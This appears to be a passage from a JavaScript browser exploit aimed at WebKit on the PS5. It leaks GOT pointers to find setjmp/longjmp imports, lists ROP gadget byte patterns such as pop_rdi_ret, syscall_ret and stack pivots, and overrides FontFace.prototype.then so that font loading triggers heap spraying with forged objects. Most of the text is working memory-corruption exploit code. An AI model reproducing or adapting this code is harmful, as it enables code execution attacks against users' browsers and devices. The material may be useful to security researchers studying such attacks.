  fr_log('MEASURE-GOT-Q-MID', 's336=' + qoff(0xa80) + '@' + q('s336') + '|s392=' + qoff(0xc40) + '@' + q('s392') + '|lj=' + qoff(0x2828) + '@' + q('lj') + '|errno=' + qoff(0x2950) + '@' + q('errno'));
  fr_log('MEASURE-GOT-Q-HI', 'strerror=' + qoff(0x2970) + '@' + q('strerror') + '|sj=' + qoff(0x3e38) + '@' + q('sj') + '|req=' + qoff(0x46f8) + '@' + q('req') + '|memcpy=' + qoff(0x4fd0) + '@' + q('memcpy') + '|ljMinusSj=' + offhex((gotQ.lj || 0) - (gotQ.sj || 0)));
  fr_log('MEASURE-GOT-BASE', 'delta=0x' + GOT_BASE_DELTA.toString(16) + '|vtRvaHyp=0x71a0de8|gotRvaHyp=0x' + (0x71a0de8 + GOT_BASE_DELTA).toString(16));
  // Dump external pointers in the GOT range (GOT+0x0..0x6000) as
  // gotOffset@value so setjmp/longjmp and other imports can be identified.
  const gotExt = [];
  for (let i = 0; i < ext.length; i++) {
    if (ext[i].slot >= GOT_BASE_DELTA && ext[i].slot < GOT_DUMP_END) gotExt.push(ext[i]);
  }
  fr_log('MEASURE-GOT-DUMP-COUNT', String(gotExt.length));
  for (let i = 0; i < gotExt.length; i += 5) {
    fr_log(
      'MEASURE-GOT-DUMP-' + (i / 5),
      gotExt
        .slice(i, i + 5)
        .map((e) => '0x' + (e.slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(e.value))
        .join(','),
    );
  }
  // Candidate setjmp/longjmp pairs inside the GOT: values 0x50 apart.
  // Slot order is not assumed; the 14.20 slots (0x2828, 0x3e38) differ.
  const gotSorted = gotExt
    .filter((e) => e.value >= 0x800000200)
    .slice()
    .sort((a, b) => a.value - b.value);
  const pair50 = [];
  const pairHits = [];
  for (let i = 0; i < gotSorted.length; i++) {
    for (let j = i + 1; j < gotSorted.length; j++) {
      const dv = gotSorted[j].value - gotSorted[i].value;
      if (dv > 0x80) break;
      const text =
        '0x' + (gotSorted[i].slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(gotSorted[i].value) +
        '~0x' + (gotSorted[j].slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(gotSorted[j].value) +
        '|dv=' + offhex(dv);
      if (dv === 0x50 && pair50.length < 18) pair50.push(text);
      if (pairHits.length < 24) pairHits.push(text);
    }
  }
  fr_log('MEASURE-GOT-PAIR50-COUNT', String(pair50.length));
  for (let i = 0; i < pair50.length && i < 18; i += 3) {
    fr_log('MEASURE-GOT-PAIR50-' + (i / 3), pair50.slice(i, i + 3).join(' | '));
  }
  fr_log('MEASURE-GOT-PAIR-COUNT', String(pairHits.length));
  for (let i = 0; i < pairHits.length && i < 12; i += 3) {
    fr_log('MEASURE-GOT-PAIR-' + (i / 3), pairHits.slice(i, i + 3).join(' | '));
  }
}
//#endregion

//#region text gadget scan (disabled: WebKit .text is execute-only)
const GADGETS = [
  { name: 'syscall_ret', pat: [0x0f, 0x05, 0xc3], max: 16 },
  { name: 'pop_rax_ret', pat: [0x58, 0xc3], max: 12 },
  { name: 'pop_rdi_ret', pat: [0x5f, 0xc3], max: 12 },
  { name: 'pop_rsi_ret', pat: [0x5e, 0xc3], max: 12 },
  { name: 'pop_rdx_ret', pat: [0x5a, 0xc3], max: 12 },
  { name: 'pop_rcx_ret', pat: [0x59, 0xc3], max: 12 },
  { name: 'pop_r8_ret', pat: [0x41, 0x58, 0xc3], max: 12 },
  { name: 'pop_r9_ret', pat: [0x41, 0x59, 0xc3], max: 12 },
  { name: 'pop_rsp_ret', pat: [0x5c, 0xc3], max: 12 },
  { name: 'store_rax_rdi_ret', pat: [0x48, 0x89, 0x07, 0xc3], max: 12 },
  { name: 'store_rax_rax_ret', pat: [0x48, 0x89, 0x00, 0xc3], max: 12 },
  { name: 'xchg_rax_rsp_ret', pat: [0x48, 0x94, 0xc3], max: 8 },
  { name: 'xchg_rsp_rdi_ret', pat: [0x48, 0x87, 0xe7, 0xc3], max: 8 },
  { name: 'mov_rsp_ptr_rdi_ret', pat: [0x48, 0x8b, 0x27, 0xc3], max: 8 },
  { name: 'mov_rsp_rdi', pat: [0x48, 0x89, 0xfc], max: 8 },
  { name: 'leave_ret', pat: [0xc9, 0xc3], max: 8 },
  { name: 'capture_mov_ptr_rdi_rsp', pat: [0x48, 0x89, 0x27], max: 16 },
  { name: 'capture_mov_ptr_rdi_d_rsp', pat: [0x48, 0x89, 0x67], max: 12 },
  { name: 'pivot_mov_rsp_ptr_rdi_d', pat: [0x48, 0x8b, 0x67], max: 12 },
  { name: 'call_rdi', pat: [0xff, 0xd7], max: 4 },
  { name: 'call_m_rdi', pat: [0xff, 0x17], max: 4 },
  { name: 'jmp_m_rdi', pat: [0xff, 0x27], max: 4 },
  { name: 'call_rax', pat: [0xff, 0xd0], max: 4 },
  { name: 'jmp_rax', pat: [0xff, 0xe0], max: 4 },
];

function fr_ctx_hex(off, patLen, len) {
  const start = Math.max(0, off - 4);
  const end = Math.min(len, off + patLen + 4);
  let out = '';
  for (let i = start; i < end; i++) {
    const b = fr_corrupted.charCodeAt(i) & 255;
    out += (b < 16 ? '0' : '') + b.toString(16);
  }
  return out;
}

async function fr_scan_text() {
  // WebKit .text is execute-only on PS5. Reading it kills the WebProcess
  // (runs 3 and 4 stopped before the first text chunk), so this is never
  // called. It stays only as a reference for a readable image.
  fr_log('MEASURE-TEXT-SKIP', 'code-pages-execute-only|fr_scan_text not called');
}
//#endregion

//#region prepare/entry
function fr_prepare() {
  for (let i = 0; i < FR_MAX_CYCLES; i++) {
    const c = document.createElement('canvas');
    c.width = c.height = 10;
    c.id = 'frc' + (i + 1);
    c.style.display = 'none';
    document.body.appendChild(c);
    fr_ctx.push(c.getContext('2d'));
    fr_keep.push([]);
    fr_spray.push([]);
  }
  while (font_sets.length < 3) font_sets.push(new FontFaceSet([]));

  Object.defineProperty(FontFace.prototype, 'then', {
    configurable: true,
    get: function () {
      if (fr_in_getter) return undefined;
      fr_in_getter = true;
      const s = fr_stage;
      try {
        if (s === 1) {
          fr_inner_sizes('FR1', fr_keep[0], 'S1', 'a');
          for (let i = 0; i < 400; i++) fr_spray[0].push(String.fromCharCode(0).repeat(824));
        } else if (s === 2) {
          fr_inner_sizes('FR2', fr_keep[1], 'S2', 'a');
          fr_make_forge_spray(fr_s_alloc_lo, fr_s_alloc_hi, 400, fr_spray[1]);
        } else {
          const d = fr_plan[s];
          if (!d) throw new Error('UNINITIALIZED-CYCLE-' + s);
          fr_inner_sizes('FR' + s, fr_keep[s - 1], 'S' + s, String.fromCharCode(d.from));
          fr_make_forge_spray(d.targetLo, d.targetHi, 500, fr_spray[s - 1]);
        }
      } catch (e) {
        fr_log('S' + s + '-ERR', e.name + ':' + e.message);
      }
      fr_in_getter = false;
      return undefined;
    },
  });
}

function check_environment() {
  if (
    typeof FontFace === 'undefined' ||
    typeof FontFaceSet !== 'function' ||
    !document.fonts ||
    typeof document.fonts.load !== 'function' ||
    !FontFaceSet.prototype ||
    typeof FontFaceSet.prototype.add !== 'function' ||
    typeof FontFaceSet.prototype.has !== 'function' ||
    typeof FontFaceSet.prototype.delete !== 'function' ||
    typeof ArrayBuffer === 'undefined' ||
    typeof Uint8Array === 'undefined' ||
    typeof Uint32Array === 'undefined' ||
    typeof DataView === 'undefined' ||
    typeof TextEncoder === 'undefined' ||
    typeof navigator === 'undefined' ||
    typeof navigator.sendBeacon !== 'function'
  ) {
    verdict('MEASURE_FAIL MISSING_API', false);
    return false;
  }
  return true;
}

async function fontseg_measure_main() {
  if (!check_environment()) return { ok: false, verdict: 'MISSING_API' };
  fr_log(
    'MEASURE-ENV',
    'rid=' + RUN_ID +
      '|ua=' + navigator.userAgent +
      '|fw=' + FW_VERSION +
      '|offsetCalibrated=' + (typeof OFFSETS !== 'undefined' && OFFSETS.calibrated ? 1 : 0) +
      '|geomCalibrated=' + (typeof GEOMETRY !== 'undefined' && GEOMETRY.calibrated ? 1 : 0),
  );
  try {
    new Worker('/hb.js');
  } catch (ignore_hb) {}
  fr_prepare();
  setTimeout(() => {
    if (!terminal) verdict('MEASURE_FAIL INCONCLUSIVE_TIMEOUT cycles=' + fr_stage, false);
  }, 300000);
  fr_init_stage_one();
  return new Promise((resolve) => {
    const timer = setInterval(() => {
      if (terminal) {
        clearInterval(timer);
        resolve({ ok: last_verdict_ok, verdict: 'done' });
      }
    }, 250);
  });
}
//#endregion
